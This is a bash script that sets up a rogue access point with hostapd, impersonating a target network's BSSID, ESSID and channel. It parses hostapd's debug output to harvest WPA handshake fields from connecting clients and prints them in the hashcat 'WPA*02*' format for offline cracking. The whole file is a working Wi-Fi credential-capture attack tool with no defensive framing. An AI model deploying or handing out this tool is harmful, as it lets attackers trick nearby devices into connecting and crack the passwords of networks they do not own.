#!/bin/bash

RED='\x1b[31m'
GREEN='\x1b[32m'
GREEN2='\x1b[92m'
GREY='\x1b[90m'
RESET='\x1b[0m'

[[ $# -ge 1 ]] && channel="$1" || read -p 'channel' channel
[[ $# -ge 2 ]] && bssid="$2" || read -p 'bssid' bssid
[[ $# -ge 3 ]] && essid="$3" || read -p 'essid' essid
[ -z "$IFACE" ] && IFACE=wlan0

if [ "$channel" -ge 36 ]; then
	band='a'
else
	band='g'
fi

cat <<EE > /tmp/hostapd.conf
interface=$IFACE
driver=nl80211
bssid=$bssid
ssid=$essid
hw_mode=$band
channel=$channel
macaddr_acl=0
auth_algs=1
ignore_broadcast_ssid=0
wpa=3
wpa_key_mgmt=WPA-PSK
wpa_pairwise=CCMP
wpa_passphrase=        
EE

rm /tmp/hostapd.log 2>/dev/null
sudo hostapd -dd -K /tmp/hostapd.conf | grep --line-buffered -e 'nl80211: RX frame' -e 'Removing station' -e 'WPA: EAPOL-Key Key MIC' -e 'WPA: PTK derivation -' -e 'WPA: Nonce1' -e 'WPA: Received EAPOL-Key from' -e 'bytes from' -e 'WPA: RX EAPOL data' | while read line
do #echo "$line" >&2
	if echo "$line" | grep -q 'nl80211: RX frame'; then
		read ap sta signal <<< $(echo "$line" | cut -d ' ' -f 4,5,8)
		sta=${sta##*=}
		signal=${signal##*=}
		signal=${signal:0:3}
		echo -e $GREY"[*] $sta -> $bssid ${signal}dBm"$RESET
	#elif echo "$line" | grep -q 'Removing station'; then
	#	sta=$(echo "$line" | cut -d ' ' -f 3)
	#	echo -e $RED"[*] deauth $sta"$RESET
	elif echo "$line" | grep -q 'WPA: PTK derivation'; then
		sta=$(echo "$line" | cut -d ' ' -f 6 | cut -d = -f 2)
	elif echo "$line" | grep -q 'WPA: Nonce1'; then
		m1_anonce=$(echo "$line" | cut -d ' ' -f 5-36 | tr -d ' ')
		echo -e "m1_anonce:$sta\t$m1_anonce" >> /tmp/hostapd.log
	elif echo "$line" | grep -q 'Received EAPOL-Key from'; then
		sta=$(echo "$line" | cut -d ' ' -f 5)
	elif echo "$line" | grep -q 'EAPOL-Key Key MIC'; then
		m2_mic=$(echo "$line" | cut -d ' ' -f 7-22 | tr -d ' ')
		echo -e "m2_mic:$sta\t$m2_mic" >> /tmp/hostapd.log
	elif echo "$line" | grep -q 'bytes from'; then
		sta=$(echo "$line" | cut -d ' ' -f 6)
	elif echo "$line" | grep 'WPA: RX EAPOL data' | grep -q ' 75 02 01 0a '; then
		m2=$(echo "$line" | cut -d ' ' -f 7-127 | tr -d ' ')
		echo -e "m2:$sta\t$m2" >> /tmp/hostapd.log
	elif echo "$line" | grep 'WPA: RX EAPOL data' | grep -q ' 5f 02 03 0a '; then
		echo -e "m4:$sta\t1" >> /tmp/hostapd.log
	fi
	
	if [ -f /tmp/hostapd.log -a -n "$sta" ]; then
		IFS=$'\t' read -r _ m1_anonce <<< $(cat /tmp/hostapd.log | grep "$sta" | grep '^m1_anonce:')
		IFS=$'\t' read -r _ m2_mic <<< $(cat /tmp/hostapd.log | grep "$sta" | grep '^m2_mic:')
		IFS=$'\t' read -r _ m2 <<< $(cat /tmp/hostapd.log | grep "$sta" | grep '^m2:')
		IFS=$'\t' read -r _ m4 <<< $(cat /tmp/hostapd.log | grep "$sta" | grep '^m4:')
		IFS=$'\t' read -r _ essid <<< $(cat /tmp/hostapd.log | grep "$sta" | grep '^essid:')
		if [ -n "$m1_anonce" -a -n "$m2_mic" -a -n "$m2" ]; then
			ap=$(echo "$bssid" | tr -d ':')
			sta=$(echo "$sta" | tr -d ':')
			essid=$(echo -n "$essid" | xxd -p)
			m2=$(echo "$m2" | sed -z "s/$m2_mic/00000000000000000000000000000000/g")
			if ! grep -q "handshake:$m2" /tmp/hostapd.log; then
				if [ -n "$m4" ]; then
					echo -e $GREEN2"[+] WPA*02*$m2_mic*$ap*$sta*$essid*$m1_anonce*$m2*80"$RESET
				else
					echo -e $GREEN"[+] WPA*02*$m2_mic*$ap*$sta*$essid*$m1_anonce*$m2*80"$RESET
				fi
				echo "handshake:$m2" >> /tmp/hostapd.log
			fi
			sed -i "/$sta/d" /tmp/hostapd.log
		fi
	fi
done
